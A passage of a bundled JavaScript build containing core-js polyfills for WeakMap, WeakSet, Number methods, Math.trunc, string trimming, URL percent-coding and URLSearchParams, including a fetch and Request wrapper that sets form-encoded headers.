              if (isObject(key) && !isExtensible(key)) {
                var state = enforceInternalState(this);
                if (!state.frozen) state.frozen = new InternalWeakMap();
                return nativeDelete(this, key) || state.frozen["delete"](key);
              }
              return nativeDelete(this, key);
            },
            has: function has(key) {
              if (isObject(key) && !isExtensible(key)) {
                var state = enforceInternalState(this);
                if (!state.frozen) state.frozen = new InternalWeakMap();
                return nativeHas(this, key) || state.frozen.has(key);
              }
              return nativeHas(this, key);
            },
            get: function get(key) {
              if (isObject(key) && !isExtensible(key)) {
                var state = enforceInternalState(this);
                if (!state.frozen) state.frozen = new InternalWeakMap();
                return nativeHas(this, key) ? nativeGet(this, key) : state.frozen.get(key);
              }
              return nativeGet(this, key);
            },
            set: function set(key, value) {
              if (isObject(key) && !isExtensible(key)) {
                var state = enforceInternalState(this);
                if (!state.frozen) state.frozen = new InternalWeakMap();
                nativeHas(this, key) ? nativeSet(this, key, value) : state.frozen.set(key, value);
              } else nativeSet(this, key, value);
              return this;
            }
          });
        } else if (hasMSEdgeFreezingBug()) {
          defineBuiltIns(WeakMapPrototype, {
            set: function set(key, value) {
              var arrayIntegrityLevel;
              if (isArray(key)) {
                if (isFrozen(key)) arrayIntegrityLevel = freeze;else if (isSealed(key)) arrayIntegrityLevel = seal;
              }
              nativeSet(this, key, value);
              if (arrayIntegrityLevel) arrayIntegrityLevel(key);
              return this;
            }
          });
        }
      }
      var nativeDelete;
      var nativeHas;
      var nativeGet;
    }
  });
  var require_es_weak_map = __commonJS({
    "node_modules/core-js/modules/es.weak-map.js": function node_modules_coreJs_modules_esWeakMapJs() {
      "use strict";

      require_es_weak_map_constructor();
    }
  });
  var require_weak_map_helpers = __commonJS({
    "node_modules/core-js/internals/weak-map-helpers.js": function node_modules_coreJs_internals_weakMapHelpersJs(exports, module2) {
      "use strict";

      var uncurryThis = require_function_uncurry_this();
      var WeakMapPrototype = WeakMap.prototype;
      module2.exports = {
        WeakMap: WeakMap,
        set: uncurryThis(WeakMapPrototype.set),
        get: uncurryThis(WeakMapPrototype.get),
        has: uncurryThis(WeakMapPrototype.has),
        remove: uncurryThis(WeakMapPrototype["delete"])
      };
    }
  });
  var require_es_weak_map_get_or_insert = __commonJS({
    "node_modules/core-js/modules/es.weak-map.get-or-insert.js": function node_modules_coreJs_modules_esWeakMapGetOrInsertJs() {
      "use strict";

      var $ = require_export();
      var WeakMapHelpers = require_weak_map_helpers();
      var IS_PURE = require_is_pure();
      var get = WeakMapHelpers.get;
      var has = WeakMapHelpers.has;
      var set = WeakMapHelpers.set;
      $({
        target: "WeakMap",
        proto: true,
        real: true,
        forced: IS_PURE
      }, {
        getOrInsert: function getOrInsert(key, value) {
          if (has(this, key)) return get(this, key);
          set(this, key, value);
          return value;
        }
      });
    }
  });
  var require_a_weak_map = __commonJS({
    "node_modules/core-js/internals/a-weak-map.js": function node_modules_coreJs_internals_aWeakMapJs(exports, module2) {
      "use strict";

      var has = require_weak_map_helpers().has;
      module2.exports = function (it) {
        has(it);
        return it;
      };
    }
  });
  var require_a_weak_key = __commonJS({
    "node_modules/core-js/internals/a-weak-key.js": function node_modules_coreJs_internals_aWeakKeyJs(exports, module2) {
      "use strict";

      var WeakMapHelpers = require_weak_map_helpers();
      var weakmap = new WeakMapHelpers.WeakMap();
      var set = WeakMapHelpers.set;
      var remove = WeakMapHelpers.remove;
      module2.exports = function (key) {
        set(weakmap, key, 1);
        remove(weakmap, key);
        return key;
      };
    }
  });
  var require_es_weak_map_get_or_insert_computed = __commonJS({
    "node_modules/core-js/modules/es.weak-map.get-or-insert-computed.js": function node_modules_coreJs_modules_esWeakMapGetOrInsertComputedJs() {
      "use strict";

      var $ = require_export();
      var aCallable = require_a_callable();
      var aWeakMap = require_a_weak_map();
      var aWeakKey = require_a_weak_key();
      var WeakMapHelpers = require_weak_map_helpers();
      var IS_PURE = require_is_pure();
      var get = WeakMapHelpers.get;
      var has = WeakMapHelpers.has;
      var set = WeakMapHelpers.set;
      var FORCED = IS_PURE || !function () {
        try {
          if (WeakMap.prototype.getOrInsertComputed) (new WeakMap()).getOrInsertComputed(1, function () {
            throw 1;
          });
        } catch (error) {
          return error instanceof TypeError;
        }
      }();
      $({
        target: "WeakMap",
        proto: true,
        real: true,
        forced: FORCED
      }, {
        getOrInsertComputed: function getOrInsertComputed(key, callbackfn) {
          if (!IS_PURE) aWeakMap(this);
          aWeakKey(key);
          aCallable(callbackfn);
          if (has(this, key)) return get(this, key);
          var value = callbackfn(key);
          set(this, key, value);
          return value;
        }
      });
    }
  });
  var require_weak_map = __commonJS({
    "node_modules/core-js/es/weak-map/index.js": function node_modules_coreJs_es_weakMap_indexJs(exports, module2) {
      "use strict";

      require_es_array_iterator();
      require_es_object_to_string();
      require_es_weak_map();
      require_es_weak_map_get_or_insert();
      require_es_weak_map_get_or_insert_computed();
      var path = require_path();
      module2.exports = path.WeakMap;
    }
  });
  var require_es_weak_set_constructor = __commonJS({
    "node_modules/core-js/modules/es.weak-set.constructor.js": function node_modules_coreJs_modules_esWeakSetConstructorJs() {
      "use strict";

      var collection = require_collection();
      var collectionWeak = require_collection_weak();
      collection("WeakSet", function (init) {
        return function WeakSet2() {
          return init(this, arguments.length ? arguments[0] : void 0);
        };
      }, collectionWeak);
    }
  });
  var require_es_weak_set = __commonJS({
    "node_modules/core-js/modules/es.weak-set.js": function node_modules_coreJs_modules_esWeakSetJs() {
      "use strict";

      require_es_weak_set_constructor();
    }
  });
  var require_weak_set = __commonJS({
    "node_modules/core-js/es/weak-set/index.js": function node_modules_coreJs_es_weakSet_indexJs(exports, module2) {
      "use strict";

      require_es_array_iterator();
      require_es_object_to_string();
      require_es_weak_set();
      var path = require_path();
      module2.exports = path.WeakSet;
    }
  });
  var require_es_number_is_nan = __commonJS({
    "node_modules/core-js/modules/es.number.is-nan.js": function node_modules_coreJs_modules_esNumberIsNanJs() {
      "use strict";

      var $ = require_export();
      $({
        target: "Number",
        stat: true
      }, {
        isNaN: function isNaN2(number) {
          return number !== number;
        }
      });
    }
  });
  var require_is_nan = __commonJS({
    "node_modules/core-js/es/number/is-nan.js": function node_modules_coreJs_es_number_isNanJs(exports, module2) {
      "use strict";

      require_es_number_is_nan();
      var path = require_path();
      module2.exports = path.Number.isNaN;
    }
  });
  var require_is_integral_number = __commonJS({
    "node_modules/core-js/internals/is-integral-number.js": function node_modules_coreJs_internals_isIntegralNumberJs(exports, module2) {
      "use strict";

      var isObject = require_is_object();
      var floor = Math.floor;
      module2.exports = Number.isInteger || function isInteger(it) {
        return !isObject(it) && isFinite(it) && floor(it) === it;
      };
    }
  });
  var require_es_number_is_integer = __commonJS({
    "node_modules/core-js/modules/es.number.is-integer.js": function node_modules_coreJs_modules_esNumberIsIntegerJs() {
      "use strict";

      var $ = require_export();
      var isIntegralNumber = require_is_integral_number();
      $({
        target: "Number",
        stat: true
      }, {
        isInteger: isIntegralNumber
      });
    }
  });
  var require_is_integer = __commonJS({
    "node_modules/core-js/es/number/is-integer.js": function node_modules_coreJs_es_number_isIntegerJs(exports, module2) {
      "use strict";

      require_es_number_is_integer();
      var path = require_path();
      module2.exports = path.Number.isInteger;
    }
  });
  var require_number_is_finite = __commonJS({
    "node_modules/core-js/internals/number-is-finite.js": function node_modules_coreJs_internals_numberIsFiniteJs(exports, module2) {
      "use strict";

      var globalThis2 = require_global_this();
      var globalIsFinite = globalThis2.isFinite;
      module2.exports = Number.isFinite || function isFinite2(it) {
        return typeof it == "number" && globalIsFinite(it);
      };
    }
  });
  var require_es_number_is_finite = __commonJS({
    "node_modules/core-js/modules/es.number.is-finite.js": function node_modules_coreJs_modules_esNumberIsFiniteJs() {
      "use strict";

      var $ = require_export();
      var numberIsFinite = require_number_is_finite();
      $({
        target: "Number",
        stat: true
      }, {
        isFinite: numberIsFinite
      });
    }
  });
  var require_is_finite = __commonJS({
    "node_modules/core-js/es/number/is-finite.js": function node_modules_coreJs_es_number_isFiniteJs(exports, module2) {
      "use strict";

      require_es_number_is_finite();
      var path = require_path();
      module2.exports = path.Number.isFinite;
    }
  });
  var require_whitespaces = __commonJS({
    "node_modules/core-js/internals/whitespaces.js": function node_modules_coreJs_internals_whitespacesJs(exports, module2) {
      "use strict";

      module2.exports = "\t\n\x0B\f\r \xA0\u1680\u2000\u2001\u2002\u2003\u2004\u2005\u2006\u2007\u2008\u2009\u200A\u202F\u205F\u3000\u2028\u2029\uFEFF";
    }
  });
  var require_string_trim = __commonJS({
    "node_modules/core-js/internals/string-trim.js": function node_modules_coreJs_internals_stringTrimJs(exports, module2) {
      "use strict";

      var uncurryThis = require_function_uncurry_this();
      var requireObjectCoercible = require_require_object_coercible();
      var toString = require_to_string();
      var whitespaces = require_whitespaces();
      var replace = uncurryThis("".replace);
      var ltrim = RegExp("^[" + whitespaces + "]+");
      var rtrim = RegExp("(^|[^" + whitespaces + "])[" + whitespaces + "]+$");
      var createMethod = function createMethod(TYPE) {
        return function ($this) {
          var string = toString(requireObjectCoercible($this));
          if (TYPE & 1) string = replace(string, ltrim, "");
          if (TYPE & 2) string = replace(string, rtrim, "$1");
          return string;
        };
      };
      module2.exports = {
        start: createMethod(1),
        end: createMethod(2),
        trim: createMethod(3)
      };
    }
  });
  var require_number_parse_int = __commonJS({
    "node_modules/core-js/internals/number-parse-int.js": function node_modules_coreJs_internals_numberParseIntJs(exports, module2) {
      "use strict";

      var globalThis2 = require_global_this();
      var fails = require_fails();
      var uncurryThis = require_function_uncurry_this();
      var toString = require_to_string();
      var trim = require_string_trim().trim;
      var whitespaces = require_whitespaces();
      var $parseInt = globalThis2.parseInt;
      var Symbol2 = globalThis2.Symbol;
      var ITERATOR = Symbol2 && Symbol2.iterator;
      var hex2 = /^[+-]?0x/i;
      var exec = uncurryThis(hex2.exec);
      var FORCED = $parseInt(whitespaces + "08") !== 8 || $parseInt(whitespaces + "0x16") !== 22 || ITERATOR && !fails(function () {
        $parseInt(Object(ITERATOR));
      });
      module2.exports = FORCED ? function parseInt2(string, radix) {
        var S3 = trim(toString(string));
        return $parseInt(S3, radix >>> 0 || (exec(hex2, S3) ? 16 : 10));
      } : $parseInt;
    }
  });
  var require_es_number_parse_int = __commonJS({
    "node_modules/core-js/modules/es.number.parse-int.js": function node_modules_coreJs_modules_esNumberParseIntJs() {
      "use strict";

      var $ = require_export();
      var parseInt2 = require_number_parse_int();
      $({
        target: "Number",
        stat: true,
        forced: Number.parseInt !== parseInt2
      }, {
        parseInt: parseInt2
      });
    }
  });
  var require_parse_int = __commonJS({
    "node_modules/core-js/es/number/parse-int.js": function node_modules_coreJs_es_number_parseIntJs(exports, module2) {
      "use strict";

      require_es_number_parse_int();
      var path = require_path();
      module2.exports = path.Number.parseInt;
    }
  });
  var require_es_math_trunc = __commonJS({
    "node_modules/core-js/modules/es.math.trunc.js": function node_modules_coreJs_modules_esMathTruncJs() {
      "use strict";

      var $ = require_export();
      var trunc = require_math_trunc();
      $({
        target: "Math",
        stat: true
      }, {
        trunc: trunc
      });
    }
  });
  var require_trunc = __commonJS({
    "node_modules/core-js/es/math/trunc.js": function node_modules_coreJs_es_math_truncJs(exports, module2) {
      "use strict";

      require_es_math_trunc();
      var path = require_path();
      module2.exports = path.Math.trunc;
    }
  });
  var require_url_constructor_detection = __commonJS({
    "node_modules/core-js/internals/url-constructor-detection.js": function node_modules_coreJs_internals_urlConstructorDetectionJs(exports, module2) {
      "use strict";

      var fails = require_fails();
      var wellKnownSymbol = require_well_known_symbol();
      var DESCRIPTORS = require_descriptors();
      var IS_PURE = require_is_pure();
      var ITERATOR = wellKnownSymbol("iterator");
      module2.exports = !fails(function () {
        var url = new URL("b?a=1&b=2&c=3", "https://a");
        var params = url.searchParams;
        var params2 = new URLSearchParams("a=1&a=2&b=3");
        var result = "";
        url.pathname = "c%20d";
        params.forEach(function (value, key) {
          params["delete"]("b");
          result += key + value;
        });
        params2["delete"]("a", 2);
        params2["delete"]("b", void 0);
        return IS_PURE && (!url.toJSON || !params2.has("a", 1) || params2.has("a", 2) || !params2.has("a", void 0) || params2.has("b")) || !params.size && (IS_PURE || !DESCRIPTORS) || !params.sort || url.href !== "https://a/c%20d?a=1&c=3" || params.get("c") !== "3" || String(new URLSearchParams("?a=1")) !== "a=1" || !params[ITERATOR] || new URL("https://a@b").username !== "a" || new URLSearchParams(new URLSearchParams("a=b")).get("a") !== "b" || new URL("https://\u0442\u0435\u0441\u0442").host !== "xn--e1aybc" || new URL("https://a#\u0431").hash !== "#%D0%B1" || result !== "a1c3" || new URL("https://x", void 0).host !== "x";
      });
    }
  });
  var require_es_string_from_code_point = __commonJS({
    "node_modules/core-js/modules/es.string.from-code-point.js": function node_modules_coreJs_modules_esStringFromCodePointJs() {
      "use strict";

      var $ = require_export();
      var uncurryThis = require_function_uncurry_this();
      var toAbsoluteIndex = require_to_absolute_index();
      var $RangeError = RangeError;
      var fromCharCode = String.fromCharCode;
      var $fromCodePoint = String.fromCodePoint;
      var join = uncurryThis([].join);
      var INCORRECT_LENGTH = !!$fromCodePoint && $fromCodePoint.length !== 1;
      $({
        target: "String",
        stat: true,
        arity: 1,
        forced: INCORRECT_LENGTH
      }, {
        fromCodePoint: function fromCodePoint(x) {
          var elements = [];
          var length = arguments.length;
          var i = 0;
          var code;
          while (length > i) {
            code = +arguments[i];
            if (toAbsoluteIndex(code, 1114111) !== code) throw new $RangeError(code + " is not a valid code point");
            elements[i++] = code < 65536 ? fromCharCode(code) : fromCharCode(((code -= 65536) >> 10) + 55296, code % 1024 + 56320);
          }
          return join(elements, "");
        }
      });
    }
  });
  var require_url_percent_coding = __commonJS({
    "node_modules/core-js/internals/url-percent-coding.js": function node_modules_coreJs_internals_urlPercentCodingJs(exports, module2) {
      "use strict";

      require_es_string_from_code_point();
      var getBuiltIn = require_get_built_in();
      var uncurryThis = require_function_uncurry_this();
      var fromCharCode = String.fromCharCode;
      var fromCodePoint = getBuiltIn("String", "fromCodePoint");
      var $encodeURIComponent = encodeURIComponent;
      var $parseInt = parseInt;
      var charAt = uncurryThis("".charAt);
      var push = uncurryThis([].push);
      var replace = uncurryThis("".replace);
      var stringSlice = uncurryThis("".slice);
      var exec = uncurryThis(/./.exec);
      var FALLBACK_REPLACER = "\uFFFD";
      var VALID_HEX = /^[0-9a-f]+$/i;
      var SURROGATE = /[\uD800-\uDBFF][\uDC00-\uDFFF]|[\uD800-\uDFFF]/g;
      var parseHexOctet = function parseHexOctet(string, start) {
        var substr = stringSlice(string, start, start + 2);
        if (!exec(VALID_HEX, substr)) return NaN;
        return $parseInt(substr, 16);
      };
      var getLeadingOnes = function getLeadingOnes(octet) {
        var count = 0;
        for (var mask = 128; mask > 0 && (octet & mask) !== 0; mask >>= 1) {
          count++;
        }
        return count;
      };
      var utf8Decode = function utf8Decode(octets) {
        var codePoint = null;
        var length = octets.length;
        switch (length) {
          case 1:
            codePoint = octets[0];
            break;
          case 2:
            codePoint = (octets[0] & 31) << 6 | octets[1] & 63;
            break;
          case 3:
            codePoint = (octets[0] & 15) << 12 | (octets[1] & 63) << 6 | octets[2] & 63;
            break;
          case 4:
            codePoint = (octets[0] & 7) << 18 | (octets[1] & 63) << 12 | (octets[2] & 63) << 6 | octets[3] & 63;
            break;
        }
        if (codePoint === null || codePoint > 1114111 || codePoint >= 55296 && codePoint <= 57343 || codePoint < (length > 3 ? 65536 : length > 2 ? 2048 : length > 1 ? 128 : 0)) return null;
        return codePoint;
      };
      var replaceLoneSurrogate = function replaceLoneSurrogate(chunk) {
        return chunk.length === 2 ? chunk : FALLBACK_REPLACER;
      };
      var decode2 = function decode2(input) {
        var length = input.length;
        var result = "";
        var i = 0;
        while (i < length) {
          var decodedChar = charAt(input, i);
          if (decodedChar === "%") {
            if (charAt(input, i + 1) === "%" || i + 3 > length) {
              result += "%";
              i++;
              continue;
            }
            var octet = parseHexOctet(input, i + 1);
            if (octet !== octet) {
              result += decodedChar;
              i++;
              continue;
            }
            i += 2;
            var byteSequenceLength = getLeadingOnes(octet);
            if (byteSequenceLength === 0) {
              decodedChar = fromCharCode(octet);
            } else {
              if (byteSequenceLength === 1 || byteSequenceLength > 4) {
                result += FALLBACK_REPLACER;
                i++;
                continue;
              }
              var octets = [octet];
              var sequenceIndex = 1;
              while (sequenceIndex < byteSequenceLength) {
                i++;
                if (i + 3 > length || charAt(input, i) !== "%") break;
                var nextByte = parseHexOctet(input, i + 1);
                if (nextByte !== nextByte || nextByte > 191 || nextByte < 128) break;
                if (sequenceIndex === 1) {
                  if (octet === 224 && nextByte < 160) break;
                  if (octet === 237 && nextByte > 159) break;
                  if (octet === 240 && nextByte < 144) break;
                  if (octet === 244 && nextByte > 143) break;
                }
                push(octets, nextByte);
                i += 2;
                sequenceIndex++;
              }
              if (octets.length !== byteSequenceLength) {
                result += FALLBACK_REPLACER;
                continue;
              }
              var codePoint = utf8Decode(octets);
              if (codePoint === null) {
                for (var replacement = 0; replacement < byteSequenceLength; replacement++) result += FALLBACK_REPLACER;
                i++;
                continue;
              } else {
                decodedChar = fromCodePoint(codePoint);
              }
            }
          }
          result += decodedChar;
          i++;
        }
        return result;
      };
      var encode = function encode(input) {
        try {
          return $encodeURIComponent(input);
        } catch (error) {
          return $encodeURIComponent(replace(input, SURROGATE, replaceLoneSurrogate));
        }
      };
      module2.exports = {
        decode: decode2,
        encode: encode
      };
    }
  });
  var require_array_sort = __commonJS({
    "node_modules/core-js/internals/array-sort.js": function node_modules_coreJs_internals_arraySortJs(exports, module2) {
      "use strict";

      var arraySlice = require_array_slice();
      var floor = Math.floor;
      var _sort = function sort(array, comparefn) {
        var length = array.length;
        if (length < 8) {
          var i = 1;
          var element, j;
          while (i < length) {
            j = i;
            element = array[i];
            while (j && comparefn(array[j - 1], element) > 0) {
              array[j] = array[--j];
            }
            if (j !== i++) array[j] = element;
          }
        } else {
          var middle = floor(length / 2);
          var left = _sort(arraySlice(array, 0, middle), comparefn);
          var right = _sort(arraySlice(array, middle), comparefn);
          var llength = left.length;
          var rlength = right.length;
          var lindex = 0;
          var rindex = 0;
          while (lindex < llength || rindex < rlength) {
            array[lindex + rindex] = lindex < llength && rindex < rlength ? comparefn(left[lindex], right[rindex]) <= 0 ? left[lindex++] : right[rindex++] : lindex < llength ? left[lindex++] : right[rindex++];
          }
        }
        return array;
      };
      module2.exports = _sort;
    }
  });
  var require_web_url_search_params_constructor = __commonJS({
    "node_modules/core-js/modules/web.url-search-params.constructor.js": function node_modules_coreJs_modules_webUrlSearchParamsConstructorJs(exports, module2) {
      "use strict";

      require_es_array_iterator();
      var $ = require_export();
      var globalThis2 = require_global_this();
      var safeGetBuiltIn = require_safe_get_built_in();
      var call = require_function_call();
      var uncurryThis = require_function_uncurry_this();
      var DESCRIPTORS = require_descriptors();
      var USE_NATIVE_URL = require_url_constructor_detection();
      var percentCoding = require_url_percent_coding();
      var defineBuiltIn = require_define_built_in();
      var defineBuiltInAccessor = require_define_built_in_accessor();
      var defineBuiltIns = require_define_built_ins();
      var setToStringTag = require_set_to_string_tag();
      var createIteratorConstructor = require_iterator_create_constructor();
      var InternalStateModule = require_internal_state();
      var anInstance = require_an_instance();
      var isCallable = require_is_callable();
      var hasOwn = require_has_own_property();
      var bind = require_function_bind_context();
      var classof = require_classof();
      var anObject = require_an_object();
      var isObject = require_is_object();
      var $toString = require_to_string();
      var create = require_object_create();
      var createPropertyDescriptor = require_create_property_descriptor();
      var getIterator = require_get_iterator_internal();
      var getIteratorMethod = require_get_iterator_method_internal();
      var createIterResultObject = require_create_iter_result_object();
      var validateArgumentsLength = require_validate_arguments_length();
      var wellKnownSymbol = require_well_known_symbol();
      var arraySort = require_array_sort();
      var ITERATOR = wellKnownSymbol("iterator");
      var URL_SEARCH_PARAMS = "URLSearchParams";
      var URL_SEARCH_PARAMS_ITERATOR = URL_SEARCH_PARAMS + "Iterator";
      var setInternalState = InternalStateModule.set;
      var getInternalParamsState = InternalStateModule.getterFor(URL_SEARCH_PARAMS);
      var getInternalIteratorState = InternalStateModule.getterFor(URL_SEARCH_PARAMS_ITERATOR);
      var percentDecode = percentCoding.decode;
      var percentEncode = percentCoding.encode;
      var nativeFetch = safeGetBuiltIn("fetch");
      var NativeRequest = safeGetBuiltIn("Request");
      var Headers2 = safeGetBuiltIn("Headers");
      var RequestPrototype = NativeRequest && NativeRequest.prototype;
      var HeadersPrototype = Headers2 && Headers2.prototype;
      var TypeError2 = globalThis2.TypeError;
      var charAt = uncurryThis("".charAt);
      var join = uncurryThis([].join);
      var push = uncurryThis([].push);
      var replace = uncurryThis("".replace);
      var shift = uncurryThis([].shift);
      var splice = uncurryThis([].splice);
      var split = uncurryThis("".split);
      var stringSlice = uncurryThis("".slice);
      var plus2 = /\+/g;
      var decodeQueryComponent = function decodeQueryComponent(input) {
        return percentDecode(replace(input, plus2, " "));
      };
      var find = /[!'()~]|%20/g;
      var replacements = {
        "!": "%21",
        "'": "%27",
        "(": "%28",
        ")": "%29",
        "~": "%7E",
        "%20": "+"
      };
      var replacer = function replacer(match) {
        return replacements[match];
      };
      var _serialize = function serialize(it) {
        return replace(percentEncode(it), find, replacer);
      };
      var URLSearchParamsIterator = createIteratorConstructor(function Iterator(params, kind) {
        setInternalState(this, {
          type: URL_SEARCH_PARAMS_ITERATOR,
          target: getInternalParamsState(params).entries,
          index: 0,
          kind: kind
        });
      }, URL_SEARCH_PARAMS, function next() {
        var state = getInternalIteratorState(this);
        var target = state.target;
        var index = state.index++;
        if (!target || index >= target.length) {
          state.target = null;
          return createIterResultObject(void 0, true);
        }
        var entry = target[index];
        switch (state.kind) {
          case "keys":
            return createIterResultObject(entry.key, false);
          case "values":
            return createIterResultObject(entry.value, false);
        }
        return createIterResultObject([entry.key, entry.value], false);
      }, true);
      var URLSearchParamsState = function URLSearchParamsState(init) {
        this.entries = [];
        this.url = null;
        if (init !== void 0) {
          if (isObject(init)) this.parseObject(init);else this.parseQuery(typeof init == "string" ? charAt(init, 0) === "?" ? stringSlice(init, 1) : init : $toString(init));
        }
      };
      URLSearchParamsState.prototype = {
        type: URL_SEARCH_PARAMS,
        bindURL: function bindURL(url) {
          this.url = url;
          this.update();
        },
        parseObject: function parseObject(object) {
          var entries = this.entries;
          var iteratorMethod = getIteratorMethod(object);
          var iterator, next, step, entryIterator, entryNext, first, second;
          if (iteratorMethod) {
            iterator = getIterator(object, iteratorMethod);
            next = iterator.next;
            while (!(step = call(next, iterator)).done) {
              entryIterator = getIterator(anObject(step.value));
              entryNext = entryIterator.next;
              if ((first = call(entryNext, entryIterator)).done || (second = call(entryNext, entryIterator)).done || !call(entryNext, entryIterator).done) throw new TypeError2("Expected sequence with length 2");
              push(entries, {
                key: $toString(first.value),
                value: $toString(second.value)
              });
            }
          } else for (var key in object) if (hasOwn(object, key)) {
            push(entries, {
              key: key,
              value: $toString(object[key])
            });
          }
        },
        parseQuery: function parseQuery(query) {
          if (query) {
            var entries = this.entries;
            var attributes = split(query, "&");
            var index = 0;
            var attribute, entry;
            while (index < attributes.length) {
              attribute = attributes[index++];
              if (attribute.length) {
                entry = split(attribute, "=");
                push(entries, {
                  key: decodeQueryComponent(shift(entry)),
                  value: decodeQueryComponent(join(entry, "="))
                });
              }
            }
          }
        },
        serialize: function serialize() {
          var entries = this.entries;
          var result = [];
          var index = 0;
          var entry;
          while (index < entries.length) {
            entry = entries[index++];
            push(result, _serialize(entry.key) + "=" + _serialize(entry.value));
          }
          return join(result, "&");
        },
        update: function update() {
          this.entries.length = 0;
          this.parseQuery(this.url.query);
        },
        updateURL: function updateURL() {
          if (this.url) this.url.update();
        }
      };
      var URLSearchParamsConstructor = function URLSearchParams2() {
        anInstance(this, URLSearchParamsPrototype);
        var init = arguments.length > 0 ? arguments[0] : void 0;
        var state = setInternalState(this, new URLSearchParamsState(init));
        if (!DESCRIPTORS) this.size = state.entries.length;
      };
      var URLSearchParamsPrototype = URLSearchParamsConstructor.prototype;
      defineBuiltIns(URLSearchParamsPrototype, {
        append: function append(name, value) {
          var state = getInternalParamsState(this);
          validateArgumentsLength(arguments.length, 2);
          push(state.entries, {
            key: $toString(name),
            value: $toString(value)
          });
          if (!DESCRIPTORS) this.size++;
          state.updateURL();
        },
        "delete": function _delete(name) {
          var state = getInternalParamsState(this);
          var length = validateArgumentsLength(arguments.length, 1);
          var entries = state.entries;
          var key = $toString(name);
          var $value = length < 2 ? void 0 : arguments[1];
          var value = $value === void 0 ? $value : $toString($value);
          var index = 0;
          while (index < entries.length) {
            var entry = entries[index];
            if (entry.key === key && (value === void 0 || entry.value === value)) {
              splice(entries, index, 1);
            } else index++;
          }
          if (!DESCRIPTORS) this.size = entries.length;
          state.updateURL();
        },
        get: function get(name) {
          var entries = getInternalParamsState(this).entries;
          validateArgumentsLength(arguments.length, 1);
          var key = $toString(name);
          var index = 0;
          for (; index < entries.length; index++) {
            if (entries[index].key === key) return entries[index].value;
          }
          return null;
        },
        getAll: function getAll(name) {
          var entries = getInternalParamsState(this).entries;
          validateArgumentsLength(arguments.length, 1);
          var key = $toString(name);
          var result = [];
          var index = 0;
          for (; index < entries.length; index++) {
            if (entries[index].key === key) push(result, entries[index].value);
          }
          return result;
        },
        has: function has(name) {
          var entries = getInternalParamsState(this).entries;
          var length = validateArgumentsLength(arguments.length, 1);
          var key = $toString(name);
          var $value = length < 2 ? void 0 : arguments[1];
          var value = $value === void 0 ? $value : $toString($value);
          var index = 0;
          while (index < entries.length) {
            var entry = entries[index++];
            if (entry.key === key && (value === void 0 || entry.value === value)) return true;
          }
          return false;
        },
        set: function set(name, value) {
          var state = getInternalParamsState(this);
          validateArgumentsLength(arguments.length, 2);
          var entries = state.entries;
          var found = false;
          var key = $toString(name);
          var val = $toString(value);
          var index = 0;
          var entry;
          for (; index < entries.length; index++) {
            entry = entries[index];
            if (entry.key === key) {
              if (found) splice(entries, index--, 1);else {
                found = true;
                entry.value = val;
              }
            }
          }
          if (!found) push(entries, {
            key: key,
            value: val
          });
          if (!DESCRIPTORS) this.size = entries.length;
          state.updateURL();
        },
        sort: function sort() {
          var state = getInternalParamsState(this);
          arraySort(state.entries, function (a, b) {
            return a.key > b.key ? 1 : -1;
          });
          state.updateURL();
        },
        forEach: function forEach(callback) {
          var entries = getInternalParamsState(this).entries;
          var boundFunction = bind(callback, arguments.length > 1 ? arguments[1] : void 0);
          var index = 0;
          var entry;
          while (index < entries.length) {
            entry = entries[index++];
            boundFunction(entry.value, entry.key, this);
          }
        },
        keys: function keys() {
          return new URLSearchParamsIterator(this, "keys");
        },
        values: function values() {
          return new URLSearchParamsIterator(this, "values");
        },
        entries: function entries() {
          return new URLSearchParamsIterator(this, "entries");
        }
      }, {
        enumerable: true
      });
      defineBuiltIn(URLSearchParamsPrototype, ITERATOR, URLSearchParamsPrototype.entries, {
        name: "entries"
      });
      defineBuiltIn(URLSearchParamsPrototype, "toString", function toString() {
        return getInternalParamsState(this).serialize();
      }, {
        enumerable: true
      });
      if (DESCRIPTORS) defineBuiltInAccessor(URLSearchParamsPrototype, "size", {
        get: function size() {
          return getInternalParamsState(this).entries.length;
        },
        configurable: true,
        enumerable: true
      });
      setToStringTag(URLSearchParamsConstructor, URL_SEARCH_PARAMS);
      $({
        global: true,
        constructor: true,
        forced: !USE_NATIVE_URL
      }, {
        URLSearchParams: URLSearchParamsConstructor
      });
      if (!USE_NATIVE_URL && isCallable(Headers2)) {
        headersHas = uncurryThis(HeadersPrototype.has);
        headersSet = uncurryThis(HeadersPrototype.set);
        wrapRequestOptions = function wrapRequestOptions(init) {
          if (isObject(init)) {
            var body = init.body;
            var headers;
            if (classof(body) === URL_SEARCH_PARAMS) {
              headers = init.headers ? new Headers2(init.headers) : new Headers2();
              if (!headersHas(headers, "content-type")) {
                headersSet(headers, "content-type", "application/x-www-form-urlencoded;charset=UTF-8");
              }
              return create(init, {
                body: createPropertyDescriptor(0, $toString(body)),
                headers: createPropertyDescriptor(0, headers)
              });
            }
          }
          return init;
        };
        if (isCallable(nativeFetch)) {
          $({
            global: true,
            enumerable: true,
            dontCallGetSet: true,
            forced: true
          }, {
            fetch: function fetch3(input) {
              return nativeFetch(input, arguments.length > 1 ? wrapRequestOptions(arguments[1]) : {});
            }
          });
        }
        if (isCallable(NativeRequest)) {
          RequestConstructor = function Request2(input) {
            anInstance(this, RequestPrototype);
            return new NativeRequest(input, arguments.length > 1 ? wrapRequestOptions(arguments[1]) : {});
          };
          RequestPrototype.constructor = RequestConstructor;
          RequestConstructor.prototype = RequestPrototype;
          $({
            global: true,
            constructor: true,
            dontCallGetSet: true,
            forced: true
          }, {
            Request: RequestConstructor
          });
        }
      }
      var headersHas;
      var headersSet;
      var wrapRequestOptions;
      var RequestConstructor;
      module2.exports = {
        URLSearchParams: URLSearchParamsConstructor,
        getState: getInternalParamsState
      };
    }
  });
  var require_web_url_search_params = __commonJS({
    "node_modules/core-js/modules/web.url-search-params.js": function node_modules_coreJs_modules_webUrlSearchParamsJs() {
      "use strict";

      require_web_url_search_params_constructor();
    }
  });
  var require_web_url_search_params_delete = __commonJS({
    "node_modules/core-js/modules/web.url-search-params.delete.js": function node_modules_coreJs_modules_webUrlSearchParamsDeleteJs() {
      "use strict";

      var defineBuiltIn = require_define_built_in();
      var uncurryThis = require_function_uncurry_this();
      var toString = require_to_string();
      var validateArgumentsLength = require_validate_arguments_length();
      var $URLSearchParams = URLSearchParams;
      var URLSearchParamsPrototype = $URLSearchParams.prototype;
      var append = uncurryThis(URLSearchParamsPrototype.append);
      var $delete = uncurryThis(URLSearchParamsPrototype["delete"]);
      var forEach = uncurryThis(URLSearchParamsPrototype.forEach);
      var push = uncurryThis([].push);
      var params = new $URLSearchParams("a=1&a=2&b=3");
      params["delete"]("a", 1);
      params["delete"]("b", void 0);
